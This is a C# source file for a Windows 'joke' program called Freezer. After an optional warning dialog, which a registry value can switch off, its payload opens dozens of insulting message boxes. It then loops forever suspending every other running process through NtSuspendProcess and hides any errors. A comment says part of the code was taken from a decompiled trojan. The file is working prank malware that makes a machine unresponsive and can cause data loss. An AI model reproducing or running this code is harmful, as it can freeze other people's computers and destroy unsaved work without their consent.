using System; // General C# essentials
using System.Diagnostics; // Import for processes
using System.Runtime.InteropServices; // Import InteropServices, to make P/Invoking possible.
using System.Threading; // Threading script, for the simultaneous messages
using System.Windows.Forms; // Message boxes
using Microsoft.Win32; // Import to make registry checking possible

namespace Freezer
{
    internal class Program
    {
        // Use P/Invokes to import NtSuspendProcess (which is what Freezer uses to freeze processes)
        [DllImport("ntdll.dll")]
        public static extern void NtSuspendProcess(IntPtr processHandle);

        // Declare variable so that it is easier to suspend processes.
        public static void FreezeProcess(Process p)
        {
			using (p) // The using keyword disposes the variable after the program runs the code inside of it
			{
	            IntPtr handle = p.Handle; // Sets the handle variable to the processes handle
	            NtSuspendProcess(handle); // Suspend process using handle
			}
        }

        // Message Spam + Freezing payload
        static void payload()
        {
            int freezer_pid = Process.GetCurrentProcess().Id;
            Random rand = new Random();

            // Spam 50-128 messages.
            for (int i = 0; i < rand.Next(50, 129); i++)
            {
                new Thread(() => MessageBox.Show("Your PC is gonna be unresponsive you DUMBASS!", $"Dear {Environment.UserName}", MessageBoxButtons.OK, MessageBoxIcon.Error)).Start();
            }

            // Forever enumerate all current processes
            while (true)
            {
                // This code is taken from a decompiled version of TaskILL--A trojan which ejects the C drive should the user open up Task Manager or CMD.
                foreach (Process p in Process.GetProcesses())
                {
                    // This is the point where the PC freezes
                    if (p.Id != freezer_pid)
                    {
                        try { FreezeProcess(p); } catch { } // Attempts to suspend processes. The catch hides errors.
                    }
                }
            }
        }

        static void Main(string[] args)
        {
            RegistryKey k = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Freezer\"); // Declare registry key in HKCU\SOFTWARE\Freezer

            // Reg checking
			try
			{
				using (k)
				{
					// Checks if it meets some conditions and if it meets these conditions, a warning gets displayed
					// THIS ONLY ACCEPTS DWORD
					if (k == null || k.GetValue("disablewarn") == null || (int)k.GetValue("disablewarn") != 1)
					{
						// Warning text is a variable to reduce clutter.
						string w = $"Hello, {Environment.UserName}. You are about to run a (joke) program titled \"Freezer\". \n\n" +
							$"This program finds every process running on this computer and attempts to freeze it. \n\n" +
							$"Despite it not being destructive in nature, it could potentially cause data loss if you are not careful enough.\n\nPress OK to continue on.";

						// If OK is pressed, continue on with code (which means going to the payload), otherwise exit.
						if (MessageBox.Show(w, $"A warning to {Environment.UserName}", MessageBoxButtons.OKCancel, MessageBoxIcon.Information) == DialogResult.Cancel) { return; }
					}
				}
            }
			catch (Exception x) // Display error message and exit the application
			{
				MessageBox.Show($"Error in Registry: {x.Message}", "FATAL ERROR", MessageBoxButtons.OK, MessageBoxIcon.Error);
				return;
			}

			payload();
        }
    }
}
